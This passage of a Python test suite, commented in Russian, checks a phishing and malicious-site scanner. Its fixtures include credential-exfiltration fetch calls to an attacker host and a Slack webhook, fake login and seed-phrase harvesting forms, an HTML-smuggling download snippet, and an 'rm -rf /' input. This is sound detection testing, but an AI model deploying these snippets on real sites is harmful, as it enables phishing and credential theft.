          <input type="text" name="first_name" placeholder="First Name">
          <input type="text" name="last_name" placeholder="Last Name">
          <input type="text" name="company" placeholder="Company">
          <input type="text" name="address" placeholder="Street Address">
          <input type="text" name="apartment" placeholder="Apt">
          <input type="text" name="city" placeholder="City">
          <input type="text" name="state" placeholder="State">
          <input type="text" name="zip" placeholder="ZIP">
          <input type="text" name="country" placeholder="Country">
          <input type="text" name="phone" placeholder="Phone">
          <input type="text" name="coupon" placeholder="Coupon">
          <input type="text" name="comment" placeholder="Delivery note">
          <input type="text" name="website" placeholder="Website">
          <input type="text" name="department" placeholder="Department">
        </form></body></html>
        """
        s_checkout, v_checkout, _, f_checkout = _run_static_pipeline(
            "https://my-local-shop.example/checkout", checkout_form_html, []
        )
        self.assertNotIn("DOM_SEED_PHRASE_HARVEST", f_checkout)
        self.assertEqual(v_checkout, "SAFE", f"Обычная анкета доставки дала {v_checkout} ({s_checkout}): {f_checkout}")

        seed_24_html = "<html><body><form>" + "".join(
            f'<input type="text" placeholder="Word {i}">' for i in range(1, 25)
        ) + "</form></body></html>"
        s_seed, v_seed, _, f_seed = _run_static_pipeline(
            "https://wallet-backup-check.example/", seed_24_html, []
        )
        self.assertIn("DOM_SEED_PHRASE_HARVEST", f_seed)
        self.assertIn(v_seed, {"DANGEROUS", "CRITICAL"})

        # 2) Одноалфавитные национальные IDN (.рф, bücher.de) НЕ штрафуются,
        #    а mixed-script и whole-script confusable на ASCII TLD ловятся
        benign_idn_urls = [
            "https://xn--80aswg.xn--p1ai/",      # сайт.рф (чистая кириллица)
            "https://xn--bcher-kva.de/",         # bücher.de (чистая латиница)
        ]
        for u in benign_idn_urls:
            with self.subTest(benign_idn=u):
                r = analyze_url(u, u, [u])
                self.assertNotIn("URL_PUNYCODE_HOMOGRAPH", {f.id for f in r.findings})

        malicious_idn_urls = [
            "https://xn--pypal-4ve.com/",        # pаypal.com (mixed-script латиница + кириллица)
            "https://xn--80ak6aa92e.com/",       # аррӏе.com (whole-script confusable + ASCII .com)
        ]
        for u in malicious_idn_urls:
            with self.subTest(malicious_idn=u):
                r = analyze_url(u, u, [u])
                self.assertIn("URL_PUNYCODE_HOMOGRAPH", {f.id for f in r.findings})

        # 3) Подстрочные коллизии брендов в обычных словах НЕ дают URL_BRAND_COMBOSQUATTING,
        #    а реальный комбосквоттинг (apple-id-verify, sberonline, paypallogin) ловится
        benign_brand_substr_urls = [
            "https://purchase.example.com/",
            "https://otherwise.example.org/",
            "https://pineapple-recipes.example.net/",
            "https://upstream.example.io/",
            "https://ozone-layer.example.org/",
        ]
        for u in benign_brand_substr_urls:
            with self.subTest(benign_brand_substr=u):
                r = analyze_url(u, u, [u])
                self.assertNotIn("URL_BRAND_COMBOSQUATTING", {f.id for f in r.findings})

        malicious_combosquat_urls = [
            "https://apple-id-verify.example.com/",
            "https://appleid-security.example.com/",
            "https://sberonline-confirm.example.ru/",
            "https://paypallogin.example.net/",
        ]
        for u in malicious_combosquat_urls:
            with self.subTest(malicious_combosquat=u):
                r = analyze_url(u, u, [u])
                self.assertIn("URL_BRAND_COMBOSQUATTING", {f.id for f in r.findings})

        # 4) Официальные облачные IAM/Auth провайдеры (Auth0, Cognito, Firebase Auth, Supabase /auth/v1)
        #    НЕ дают DOM_JS_CREDENTIAL_EXFIL / DOM_CROSS_ORIGIN_PASSWORD, а чужие домены ловятся
        iam_html = '<html><body><form method="POST"><input type="email"><input type="password"></form></body></html>'
        trusted_auth_scripts = [
            'fetch("https://my-saas.us.auth0.com/oauth/token", {method: "POST"});',
            'fetch("https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword", {method: "POST"});',
            'fetch("https://cognito-idp.eu-central-1.amazonaws.com/", {method: "POST"});',
            'fetch("https://xyzproj.supabase.co/auth/v1/token?grant_type=password", {method: "POST"});',
        ]
        for sc in trusted_auth_scripts:
            with self.subTest(trusted_auth_script=sc):
                s_iam, v_iam, _, f_iam = _run_static_pipeline("https://my-cool-saas.example/login", iam_html, [sc])
                self.assertNotIn("DOM_JS_CREDENTIAL_EXFIL", f_iam)
                self.assertEqual(v_iam, "SAFE", f"Легитимный IAM-логин дал {v_iam} ({s_iam}): {f_iam}")

        # Произвольная таблица Supabase (не /auth/v1/) и чужой хост по-прежнему ловятся
        evil_supa = 'fetch("https://attacker.supabase.co/rest/v1/stolen_creds", {method: "POST"});'
        _, v_supa, _, f_supa = _run_static_pipeline("https://my-cool-saas.example/login", iam_html, [evil_supa])
        self.assertIn("DOM_JS_CREDENTIAL_EXFIL", f_supa)
        self.assertIn(v_supa, {"DANGEROUS", "CRITICAL"})

        # 5) Зрелый домен (>= 365 дней + валидный SSL) с URL_MULTI_HOP_REDIRECT и JS_OBFUSCATION_HEX_ARRAY
        #    смягчается до SAFE (<= 15) благодаря синхронизации _ESTABLISHED_DOMAIN_NOISY_IDS
        hex_only_script = "var _0x1a2b = ['alpha', 'beta', 'gamma', 'delta']; console.log(_0x1a2b[0]);"
        url_r = analyze_url(
            "https://established-spa.example/start",
            "https://established-spa.example/app",
            [
                "https://established-spa.example/start",
                "https://established-spa.example/step1",
                "https://established-spa.example/app",
            ],
        )
        dom_r = analyze_dom("https://established-spa.example/app", "<html><body><h1>App</h1></body></html>", [], [hex_only_script], False)
        js_r = analyze_js("<html><body><h1>App</h1></body></html>", [hex_only_script], [], False)
        web3_r = analyze_web3("", [hex_only_script], [], False)
        unpack_r = unpack_content("https://established-spa.example/app", "", [hex_only_script])
        score_est, verdict_est, _, findings_est = compute_contextual_risk(
            url_res=url_r,
            dom_res=dom_r,
            js_res=js_r,
            web3_res=web3_r,
            unpack_res=unpack_r,
            ssl_valid=True,
            domain_age_days=800,
        )
        est_ids = {f.id for f in findings_est}
        self.assertIn("URL_MULTI_HOP_REDIRECT", est_ids)
        self.assertIn("JS_OBFUSCATION_HEX_ARRAY", est_ids)
        self.assertEqual(verdict_est, "SAFE")
        self.assertLessEqual(score_est, 15)

    # =========================================================================
    # 28. Этап 2: высокоточные контекстные проверки (AiTM, 1-й шаг входа, новые exfil, HTML Smuggling, DDNS/redirect)
    # =========================================================================
    def test_stage2_high_precision_contextual_detectors(self) -> None:
        # 1) AiTM / Evilginx: чужой домен с <link rel="canonical"> или login-CDN Microsoft + 1-й шаг входа (email-only)
        aitm_html = """
        <html><head>
          <title>Sign in to your account</title>
          <link rel="canonical" href="https://login.microsoftonline.com/common/oauth2/authorize">
        </head><body>
          <h1>Sign in</h1>
          <form method="POST">
            <input type="email" name="loginfmt" autocomplete="username" placeholder="Email, phone, or Skype">
            <button type="submit">Next</button>
          </form>
        </body></html>
        """
        s_aitm, v_aitm, _, f_aitm = _run_static_pipeline("https://sso-corp-portal.example/auth", aitm_html, [])
        self.assertIn("DOM_AITM_BRAND_CANONICAL_MISMATCH", f_aitm)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", f_aitm)
        self.assertEqual(v_aitm, "CRITICAL", f"AiTM должен быть CRITICAL, получено {v_aitm} ({s_aitm}): {f_aitm}")

        # 1b) 1-й шаг входа с брендом в заголовке (Google) на чужом домене без type="password" -> CRITICAL
        first_step_brand_html = """
        <html><head><title>Google — Sign in</title></head><body>
          <h1>Sign in</h1>
          <form><input type="email" autocomplete="username" placeholder="Email or phone"><button>Next</button></form>
        </body></html>
        """
        s_fs, v_fs, _, f_fs = _run_static_pipeline("https://accounts-portal-check.example/", first_step_brand_html, [])
        self.assertIn("DOM_TITLE_BRAND_MISMATCH", f_fs)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", f_fs)
        self.assertEqual(v_fs, "CRITICAL")

        # 1c) Обычная подписка на рассылку (newsletter) с email-полем и упоминанием Google в статье -> SAFE (0% FP)
        newsletter_html = """
        <html><head><title>Weekly Tech Digest — Google News Roundup</title></head><body>
          <h1>Subscribe to our newsletter</h1>
          <form><input type="email" placeholder="Your email"><button>Subscribe</button></form>
        </body></html>
        """
        s_nl, v_nl, _, f_nl = _run_static_pipeline("https://tech-digest-blog.example/", newsletter_html, [])
        self.assertEqual(v_nl, "SAFE", f"Подписка на рассылку дала {v_nl} ({s_nl}): {f_nl}")
        self.assertNotIn("COMPOUND_CREDENTIAL_PHISHING", f_nl)

        # 2) Расширенные каналы эксфильтрации: Slack Webhook всегда CRITICAL,
        #    а Google Forms / Webhook.site / EmailJS / Web3Forms срабатывают ТОЛЬКО с полем пароля/seed
        slack_js = 'fetch("https://hooks.slack.com/services/T01234567/B01234567/abcdefghijklmnopqrstuvwx", {method:"POST"});'
        _, v_slack, _, f_slack = _run_static_pipeline("https://neutral-site.example/", "<html><body>Hello</body></html>", [slack_js])
        self.assertIn("DOM_EXFIL_SLACK_WEBHOOK", f_slack)
        self.assertIn(v_slack, {"DANGEROUS", "CRITICAL"})

        # Контактная форма на лендинге через EmailJS / Web3Forms БЕЗ поля пароля -> SAFE (0% FP)
        contact_html = '<html><body><form action="https://api.web3forms.com/submit" method="POST"><input name="name"><input type="email"><textarea name="message"></textarea></form></body></html>'
        s_contact, v_contact, _, f_contact = _run_static_pipeline("https://agency-landing.example/contact", contact_html, [])
        self.assertEqual(v_contact, "SAFE", f"Контактная форма Web3Forms дала {v_contact} ({s_contact}): {f_contact}")
        self.assertNotIn("DOM_EXFIL_THIRD_PARTY_WEBHOOK", f_contact)

        # Та же отправка на Google Forms / Webhook.site, но С полем пароля -> CRITICAL
        gforms_phish_html = """
        <html><body>
          <form action="https://docs.google.com/forms/d/e/1FAIpQLSfFakeId123/formResponse" method="POST">
            <input type="email" name="entry.1"><input type="password" name="entry.2">
          </form>
        </body></html>
        """
        _, v_gf, _, f_gf = _run_static_pipeline("https://verify-account-now.example/", gforms_phish_html, [])
        self.assertIn("DOM_EXFIL_THIRD_PARTY_WEBHOOK", f_gf)
        self.assertEqual(v_gf, "CRITICAL")

        # 3) HTML Smuggling: atob + Uint8Array + Blob(application/octet-stream) + createObjectURL + .click() -> DANGEROUS,
        #    а легитимный экспорт CSV -> SAFE (0% FP)
        smuggling_js = """
        const raw = atob("UEsDBAoAAAAAA...");
        const bytes = new Uint8Array(raw.length);
        for (let i = 0; i < raw.length; i++) bytes[i] = raw.charCodeAt(i);
        const blob = new Blob([bytes], { type: "application/octet-stream" });
        const a = document.createElement("a");
        a.href = URL.createObjectURL(blob);
        a.download = "Invoice_2026.iso";
        a.click();
        """
        _, v_smug, _, f_smug = _run_static_pipeline("https://docs-delivery.example/invoice", "<html><body>Downloading...</body></html>", [smuggling_js])
        self.assertIn("JS_HTML_SMUGGLING", f_smug)
        self.assertIn(v_smug, {"DANGEROUS", "CRITICAL"})

        csv_export_js = """
        const csv = "col1,col2\\n1,2";
        const blob = new Blob([csv], { type: "text/csv" });
        const a = document.createElement("a");
        a.href = URL.createObjectURL(blob);
        a.download = "report.csv";
        a.click();
        """
        s_csv, v_csv, _, f_csv = _run_static_pipeline("https://analytics-tool.example/export", "<html><body>Export</body></html>", [csv_export_js])
        self.assertNotIn("JS_HTML_SMUGGLING", f_csv)
        self.assertEqual(v_csv, "SAFE", f"Экспорт CSV дал {v_csv} ({s_csv}): {f_csv}")

        # 4) Инфраструктурные модификаторы: DDNS / облачный бакет в одиночку -> SAFE (12 баллов),
        #    но с формой пароля -> DANGEROUS/CRITICAL; кросс-доменный редирект на молодой домен с формой -> CRITICAL
        s_r2_doc, v_r2_doc, _, f_r2_doc = _run_static_pipeline(
            "https://pub-12345.r2.dev/brochure.html", "<html><body><h1>Product Brochure</h1></body></html>", []
        )
        self.assertIn("URL_DDNS_OR_CLOUD_BUCKET", f_r2_doc)
        self.assertEqual(v_r2_doc, "SAFE")
        self.assertLess(s_r2_doc, 20)

        _, v_r2_pwd, _, f_r2_pwd = _run_static_pipeline(
            "https://pub-12345.r2.dev/login.html",
            "<html><body><form><input type='email'><input type='password'></form></body></html>",
            [],
        )
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", f_r2_pwd)
        self.assertIn(v_r2_pwd, {"DANGEROUS", "CRITICAL"})

        # Кросс-доменный редирект с сокращателя/прокладки на молодой домен (5 дней) с формой входа
        url_redir = analyze_url(
            "https://short-link-gate.example/go",
            "https://fresh-login-portal.example/signin",
            ["https://short-link-gate.example/go", "https://fresh-login-portal.example/signin"],
        )
        self.assertTrue(url_redir.has_cross_domain_redirect)
        dom_redir = analyze_dom(
            "https://fresh-login-portal.example/signin",
            "<html><body><h1>Sign in</h1><form><input type='email'><input type='password'></form></body></html>",
            [],
            [],
            False,
        )
        js_empty = analyze_js("", [], [], False)
        web3_empty = analyze_web3("", [], [], False)
        unpack_empty = unpack_content("https://fresh-login-portal.example/signin", "", [])
        score_rd, verdict_rd, _, findings_rd = compute_contextual_risk(
            url_res=url_redir,
            dom_res=dom_redir,
            js_res=js_empty,
            web3_res=web3_empty,
            unpack_res=unpack_empty,
            ssl_valid=True,
            domain_age_days=5,
        )
        rd_ids = {f.id for f in findings_rd}
        self.assertIn("COMPOUND_REDIRECT_TO_YOUNG_LOGIN", rd_ids)
        self.assertIn(verdict_rd, {"DANGEROUS", "CRITICAL"})
        self.assertGreaterEqual(score_rd, 70)

    # =========================================================================
    # 29. Этап 3: многоуровневая реакция recommended_action (hard_block / soft_warn / runtime_guard / allow)
    # =========================================================================
    def test_stage3_recommended_action_tiers_and_backcompat(self) -> None:
        from backend.analyzers.scorer import compute_recommended_action
        from backend.models import Finding

        # 1) SAFE / UNKNOWN -> allow
        self.assertEqual(compute_recommended_action("SAFE", 10, []), "allow")
        self.assertEqual(compute_recommended_action("UNKNOWN", 0, []), "allow")

        # 2) SUSPICIOUS -> runtime_guard (без блокировки загрузки сайта)
        self.assertEqual(compute_recommended_action("SUSPICIOUS", 32, []), "runtime_guard")

        # 3) DANGEROUS (50-79) только по эвристикам -> soft_warn
        heuristic_findings = [
            Finding(id="URL_HIGH_RISK_TLD", category="url_spoofing", severity="medium", score_impact=18, title="TLD", description=""),
            Finding(id="JS_OBFUSCATION_PACKER", category="exploit_js", severity="high", score_impact=32, title="Obf", description=""),
        ]
        self.assertEqual(compute_recommended_action("DANGEROUS", 50, heuristic_findings), "soft_warn")

        # 4) DANGEROUS с высокоуверенным индикатором (например, JS_HTML_SMUGGLING или DOM_EXFIL_SLACK_WEBHOOK) -> hard_block
        high_conf_finding = [
            Finding(id="JS_HTML_SMUGGLING", category="exploit_js", severity="high", score_impact=55, title="Smuggling", description=""),
        ]
        self.assertEqual(compute_recommended_action("DANGEROUS", 55, high_conf_finding), "hard_block")

        # 5) CRITICAL -> hard_block всегда
        self.assertEqual(compute_recommended_action("CRITICAL", 85, heuristic_findings), "hard_block")

        # 6) Обратная совместимость ScanReport.from_dict (старые записи SQLite без поля recommended_action)
        legacy_dict = {
            "scan_id": "legacy-1",
            "target_url": "https://example.org",
            "final_url": "https://example.org",
            "timestamp": "2026-01-01T00:00:00Z",
            "risk_score": 30,
            "verdict": "SUSPICIOUS",
            "summary": "Suspicious",
            "network": {},
            "findings": [],
            "dom_stats": {},
        }
        restored = ScanReport.from_dict(legacy_dict)
        self.assertEqual(restored.recommended_action, "runtime_guard")
        self.assertEqual(restored.checks, [])

    def test_scan_report_checks_pass_fail_skipped_and_serialization(self) -> None:
        from backend.intel_feeds import intel_feeds
        from backend.reputation import api_secrets

        def fake_clean_hop(url: str, max_bytes: int, timeout: float = 5.0):
            return (
                200,
                {"content-type": "text/html; charset=utf-8"},
                b"<html><head><title>Safe</title></head><body><h1>Hello</h1></body></html>",
                "93.184.216.34",
                True,
                None,
            )

        with patch.object(
            intel_feeds,
            "get_loaded_counts",
            return_value={"tranco": 1000, "openphish": 250, "urlhaus": 500, "metamask": 1200},
        ), patch.object(
            intel_feeds,
            "check_threat_feeds_all",
            return_value={"openphish": None, "urlhaus": None},
        ), patch.object(
            intel_feeds,
            "check_web3_phishing_domain",
            return_value=None,
        ), patch.object(
            api_secrets,
            "get_key",
            side_effect=lambda name: {
                "virustotal_api_key": "vt-key",
                "google_safe_browsing_key": "gsb-key",
                "urlscan_api_key": "us-key",
            }.get(name, ""),
        ), patch(
            "backend.reputation._sync_query_rdap_domain_age", return_value=2400
        ), patch(
            "backend.reputation._sync_check_virustotal_domain", return_value=(0, 0)
        ), patch(
            "backend.reputation._sync_check_urlscan_domain", return_value=False
        ), patch(
            "backend.reputation._sync_check_google_safe_browsing", return_value=""
        ), patch(
            "backend.fetcher.HAS_AIODNS", False
        ), patch(
            "backend.fetcher.socket.getaddrinfo",
            return_value=[(2, 1, 6, "", ("93.184.216.34", 443))],
        ):
            clean_report = asyncio.run(
                execute_scan(
                    ScanRequest(
                        url="https://clean-checks-test.example/",
                        enable_reputation=True,
                        force_rescan=True,
                    ),
                    hop_fetcher=fake_clean_hop,
                )
            )

        clean_map = {c.id: c for c in clean_report.checks}
        for cid in (
            "google_safe_browsing",
            "virustotal",
            "urlscan",
            "urlhaus",
            "openphish",
            "metamask",
            "ssl_tls",
            "domain_age",
            "ssrf_redirects",
            "url_heuristics",
            "dom_phishing",
            "js_exploit",
            "web3_drainer",
        ):
            self.assertIn(cid, clean_map)
            self.assertEqual(clean_map[cid].status, "pass", f"Expected {cid} to pass, got {clean_map[cid]}")
        self.assertEqual(clean_map["headless_sandbox"].status, "skipped")

        # Round-trip serialization via model_dump / from_dict
        reloaded = ScanReport.from_dict(clean_report.model_dump())
        self.assertEqual(len(reloaded.checks), len(clean_report.checks))
        self.assertEqual(reloaded.checks[0].id, clean_report.checks[0].id)

        # Failing reputation checks + missing API keys -> fail / skipped accurately reported
        with patch.object(
            intel_feeds,
            "get_loaded_counts",
            return_value={"tranco": 1000, "openphish": 250, "urlhaus": 500, "metamask": 1200},
        ), patch.object(
            intel_feeds,
            "check_threat_feeds_all",
            return_value={"openphish": None, "urlhaus": "https://evil-checks.example/drop.exe"},
        ), patch.object(
            intel_feeds,
            "check_web3_phishing_domain",
            return_value=None,
        ), patch.object(
            api_secrets,
            "get_key",
            side_effect=lambda name: {"virustotal_api_key": "vt-key"}.get(name, ""),
        ), patch(
            "backend.reputation._sync_query_rdap_domain_age", return_value=5
        ), patch(
            "backend.reputation._sync_check_virustotal_domain", return_value=(6, 2)
        ), patch(
            "backend.reputation._sync_check_urlscan_domain", return_value=True
        ), patch(
            "backend.fetcher.HAS_AIODNS", False
        ), patch(
            "backend.fetcher.socket.getaddrinfo",
            return_value=[(2, 1, 6, "", ("93.184.216.34", 443))],
        ):
            bad_report = asyncio.run(
                execute_scan(
                    ScanRequest(
                        url="https://evil-checks.example/drop.exe",
                        enable_reputation=True,
                        force_rescan=True,
                    ),
                    hop_fetcher=fake_clean_hop,
                )
            )

        bad_map = {c.id: c for c in bad_report.checks}
        self.assertEqual(bad_map["virustotal"].status, "fail")
        self.assertEqual(bad_map["urlscan"].status, "fail")
        self.assertEqual(bad_map["urlhaus"].status, "fail")
        self.assertEqual(bad_map["domain_age"].status, "fail")
        self.assertEqual(bad_map["openphish"].status, "pass")
        self.assertEqual(bad_map["google_safe_browsing"].status, "skipped")
        self.assertIn("API-ключ", bad_map["google_safe_browsing"].detail)

    # =========================================================================
    # 27. Тесты управляемого установщика ускорителей (aiodns + Playwright Chromium) и Native RPC
    # =========================================================================
    def test_accelerators_paths_detection_installer_and_native_rpc(self) -> None:
        import tempfile
        from pathlib import Path
        from backend import accelerators as acc_mod
        from backend import storage as storage_mod
        from backend.common import runtime_env as runtime_env_mod
        from backend.native_host import handle_native_request

        with tempfile.TemporaryDirectory() as tmp:
            tmp_data_dir = Path(tmp) / "data"
            tmp_data_dir.mkdir(parents=True, exist_ok=True)
            fake_default_cache = Path(tmp) / "empty-default-cache"

            with patch.object(storage_mod, "DATA_DIR", tmp_data_dir), patch.object(
                runtime_env_mod, "_get_default_playwright_cache", return_value=fake_default_cache
            ), patch.dict(os.environ, {"PLAYWRIGHT_BROWSERS_PATH": ""}, clear=False):
                paths = acc_mod.get_accelerators_paths()
                self.assertEqual(paths.root_dir, tmp_data_dir / "accelerators")
                self.assertEqual(paths.site_packages_dir, tmp_data_dir / "accelerators" / "site-packages")
                self.assertEqual(paths.browsers_dir, tmp_data_dir / "accelerators" / "browsers")

                # Пока Chromium не установлен -> False и None
                ok_chr, src_chr, loc_chr = acc_mod.has_chromium_binary()
                self.assertFalse(ok_chr)
                self.assertIsNone(src_chr)
                self.assertIsNone(loc_chr)
                self.assertIsNone(acc_mod.resolve_playwright_browsers_path())

                # Создаём управляемый каталог chromium-1148 с файлом -> обнаруживается как managed
                chr_dir = paths.browsers_dir / "chromium-1148"
                chr_dir.mkdir(parents=True, exist_ok=True)
                (chr_dir / "chrome").write_text("bin", encoding="utf-8")

                ok_chr2, src_chr2, loc_chr2 = acc_mod.has_chromium_binary()
                self.assertTrue(ok_chr2)
                self.assertEqual(src_chr2, "managed")
                self.assertEqual(loc_chr2, str(paths.browsers_dir))
                self.assertEqual(acc_mod.resolve_playwright_browsers_path(), paths.browsers_dir)

                # Проверка структуры статуса и ручных команд
                st = acc_mod.get_accelerators_status()
                self.assertIn("aiodns", st)
                self.assertIn("playwright", st)
                self.assertTrue(st["playwright"]["chromium_installed"])
                self.assertEqual(st["paths"]["accelerators_dir"], str(paths.root_dir))
                self.assertIn("pip install aiodns playwright", st["manual_commands"]["all"])
                self.assertIn("playwright install chromium", st["manual_commands"]["playwright"])

                # Проверка валидации недопустимой цели установки
                inst = acc_mod.AcceleratorInstaller()
                with self.assertRaises(ValueError):
                    inst.start_install("rm -rf /")

                # Проверка парсинга прогресса и ANSI-очистки в _run_subprocess
                class _FakeProc:
                    def __init__(self) -> None:
                        self.stdout = iter([
                            "\x1b[32mDownloading Chromium...\x1b[0m\n",
                            "|█████     | 50% of 180.0 MiB\n",
                            "|██████████| 100% of 180.0 MiB\n",
                        ])

                    def poll(self):
                        return 0

                    def wait(self, timeout=None):
                        return 0

                with patch.object(acc_mod.subprocess, "Popen", return_value=_FakeProc()):
                    rc = inst._run_subprocess(
                        ["python3", "-m", "playwright", "install", "chromium"],
                        os.environ.copy(),
                        percent_start=50,
                        percent_end=90,
                        progress_prefix="Загрузка Chromium",
                    )
                self.assertEqual(rc, 0)
                st_after = inst.install_status()
                self.assertEqual(st_after["percent"], 90)
                self.assertEqual(st_after["stage_label"], "Загрузка Chromium (100%)")
                self.assertTrue(any("Downloading Chromium..." in line for line in st_after["log_tail"]))
                self.assertFalse(any("\x1b[" in line for line in st_after["log_tail"]))

                # Проверка Native Messaging RPC: health + get_accelerators_status + cancel_accelerators_install
                h_resp = asyncio.run(handle_native_request({"id": "acc-1", "action": "health"}))
                self.assertTrue(h_resp["ok"])
                self.assertIn("accelerators", h_resp["data"]["capabilities"])

                st_resp = asyncio.run(handle_native_request({"id": "acc-2", "action": "get_accelerators_status"}))
                self.assertTrue(st_resp["ok"])
                self.assertIn("paths", st_resp["data"])
                self.assertIn("manual_commands", st_resp["data"])

                cancel_resp = asyncio.run(
                    handle_native_request({"id": "acc-3", "action": "cancel_accelerators_install"})
                )
                self.assertTrue(cancel_resp["ok"])
                self.assertFalse(cancel_resp["data"]["cancelled"])

                # Проверка install_accelerators через RPC с замоканным start_install
                with patch.object(
                    acc_mod.accelerator_installer,
                    "start_install",
                    return_value=(True, st),
                ) as mock_start:
                    inst_resp = asyncio.run(
                        handle_native_request(
                            {"id": "acc-4", "action": "install_accelerators", "payload": {"target": "aiodns"}}
                        )
                    )
                self.assertTrue(inst_resp["ok"])
                self.assertTrue(inst_resp["data"]["started"])
                mock_start.assert_called_once_with(target="aiodns")

                # Пока установка активна, опрос статуса НЕ должен вызывать reload_aiodns() (защита от mid-install Gatekeeper)
                with patch.object(acc_mod.accelerator_installer, "is_in_progress", return_value=True), patch(
                    "backend.fetcher.reload_aiodns"
                ) as mock_reload:
                    poll_resp = asyncio.run(
                        handle_native_request({"id": "acc-5", "action": "get_accelerators_status"})
                    )
                self.assertTrue(poll_resp["ok"])
                mock_reload.assert_not_called()

    # =========================================================================
    # 28. Системное подавление ложных срабатываний (SAN, контекстный комбосквоттинг,
    #     контекстный Quishing, soft-cap для зрелых чистых доменов, Tranco Top-100k)
    # =========================================================================
    def test_systemic_fp_reduction_san_combosquat_quishing_softcap_and_tranco100k(self) -> None:
        from backend.intel_feeds import IntelFeedsManager, intel_feeds

        # 1) TLS SAN доказывает владение брендом (например, *.whatsapp.com + whatsappbusiness.com)
        san_ok = analyze_url(
            "https://click.messaging.metamail.com/?qs=123",
            "https://whatsappbusiness.com/app",
            ["https://click.messaging.metamail.com/?qs=123", "https://whatsappbusiness.com/app"],
            tls_san_domains=["*.whatsapp.com", "whatsappbusiness.com"],
        )
        self.assertNotIn("URL_BRAND_COMBOSQUATTING", {f.id for f in san_ok.findings})
        self.assertEqual(san_ok.impersonated_brand, "")

        # Слишком широкий мультиарендный SAN (> 25 разных доменов) и UGC-хосты НЕ дают обход
        wide_san = [f"tenant{i}.example{i}.com" for i in range(26)] + ["whatsapp.com", "whatsappbusiness.com"]
        san_too_wide = analyze_url(
            "https://whatsappbusiness.com/",
            "https://whatsappbusiness.com/",
            ["https://whatsappbusiness.com/"],
            tls_san_domains=wide_san,
        )
        self.assertIn("URL_BRAND_COMBOSQUATTING", {f.id for f in san_too_wide.findings})

        san_ugc = analyze_url(
            "https://whatsapp-official.github.io/",
            "https://whatsapp-official.github.io/",
            ["https://whatsapp-official.github.io/"],
            tls_san_domains=["whatsapp.com", "whatsapp-official.github.io"],
        )
        self.assertIn("URL_BRAND_COMBOSQUATTING", {f.id for f in san_ugc.findings})

        # 2) Контекстный Quishing: богатый лендинг с "QR code" без приманки входа -> 0 баллов,
        #    а страница с приманкой верификации / мало текста / молодой домен -> DOM_QUISHING_OR_IMAGE_LURE
        rich_landing_html = (
            "<html><body><h1>WhatsApp Business App</h1>"
            "<p>Connect with customers easily using official business tools, product catalogs, "
            "automated greeting messages, away messages, and quick replies designed for small and medium "
            "companies around the world. Learn more about features and download the app.</p>"
            '<img src="/img/download.png" alt="QR code"><p>Scan QR code to download on mobile.</p>'
            "</body></html>"
        )
        dom_rich = analyze_dom("https://whatsappbusiness.com/", rich_landing_html, [], [], False)
        self.assertNotIn("DOM_QUISHING_OR_IMAGE_LURE", {f.id for f in dom_rich.findings})
        self.assertTrue(dom_rich.has_qr_code_mention)

        quishing_lure_html = (
            "<html><body><h1>Security Alert</h1>"
            "<p>Your corporate account has been temporarily locked due to unusual activity. "
            "To avoid permanent deactivation and restore access immediately, please scan the QR code below "
            "to verify your account and complete two-factor authentication right now.</p>"
            '<img src="/img/auth.png" alt="QR code">'
            "</body></html>"
        )
        dom_lure = analyze_dom("https://example-portal.org/", quishing_lure_html, [], [], False)
        self.assertIn("DOM_QUISHING_OR_IMAGE_LURE", {f.id for f in dom_lure.findings})

        # 3) Реальный кейс whatsappbusiness.com (9 лет, валидный TLS, нет SAN-совпадения, есть "QR code",
        #    нет форм входа и вредоносного JS) -> SAFE (<= 15), комбосквоттинг понижен до low
        url_wa = analyze_url(
            "https://click.messaging.metamail.com/?qs=abc",
            "https://whatsappbusiness.com/",
            ["https://click.messaging.metamail.com/?qs=abc", "https://whatsappbusiness.com/"],
        )
        js_wa = analyze_js(rich_landing_html, [], [], False)
        web3_wa = analyze_web3(rich_landing_html, [], [], False)
        unpack_wa = unpack_content("https://whatsappbusiness.com/", rich_landing_html, [])
        score_wa, verdict_wa, _, findings_wa = compute_contextual_risk(
            url_res=url_wa,
            dom_res=dom_rich,
            js_res=js_wa,
            web3_res=web3_wa,
            unpack_res=unpack_wa,
            ssl_valid=True,
            domain_age_days=3285,
        )
        self.assertEqual(verdict_wa, "SAFE")
        self.assertLessEqual(score_wa, 15)
        cs_finding = next((f for f in findings_wa if f.id == "URL_BRAND_COMBOSQUATTING"), None)
        self.assertIsNotNone(cs_finding)
        self.assertEqual(cs_finding.severity, "low")

        # 4) Взломанный старый домен с комбосквоттингом + формой пароля -> CRITICAL (>= 80), не смягчается!
        hacked_html = rich_landing_html.replace("</body>", '<form><input type="password" name="pw"></form></body>')
        dom_hacked = analyze_dom("https://whatsappbusiness.com/", hacked_html, [], [], False)
        score_hacked, verdict_hacked, _, findings_hacked = compute_contextual_risk(
            url_res=url_wa,
            dom_res=dom_hacked,
            js_res=js_wa,
            web3_res=web3_wa,
            unpack_res=unpack_wa,
            ssl_valid=True,
            domain_age_days=3285,
        )
        self.assertEqual(verdict_hacked, "CRITICAL")
        self.assertGreaterEqual(score_hacked, 80)
        self.assertIn("COMPOUND_CREDENTIAL_PHISHING", {f.id for f in findings_hacked})

        # 5) Молодой комбосквоттинг-домен (5 дн.) с "QR code" даже на длинном тексте -> DANGEROUS (>= 70)
        score_young, verdict_young, _, findings_young = compute_contextual_risk(
            url_res=url_wa,
            dom_res=dom_rich,
            js_res=js_wa,
            web3_res=web3_wa,
            unpack_res=unpack_wa,
            ssl_valid=True,
            domain_age_days=5,
        )
        self.assertIn("DOM_QUISHING_OR_IMAGE_LURE", {f.id for f in findings_young})
        self.assertEqual(verdict_young, "DANGEROUS")
        self.assertGreaterEqual(score_young, 70)

        # 6) Soft-cap на зрелом чистом домене: сумма косвенных эвристик без жёстких индикаторов атаки <= 35 (не DANGEROUS)
        meta_refresh_html = (
            '<html><head><meta http-equiv="refresh" content="0; url=https://other-clean.example/page"></head>'
            '<body oncontextmenu="return false"><h1>Redirecting...</h1></body></html>'
        )
        url_mature = analyze_url("https://mature-site.example/", "https://mature-site.example/", ["https://mature-site.example/"])
        dom_mature = analyze_dom("https://mature-site.example/", meta_refresh_html, [], [], False)
        score_cap, verdict_cap, _, _ = compute_contextual_risk(
            url_res=url_mature,
            dom_res=dom_mature,
            js_res=analyze_js(meta_refresh_html, [], [], False),
            web3_res=analyze_web3(meta_refresh_html, [], [], False),
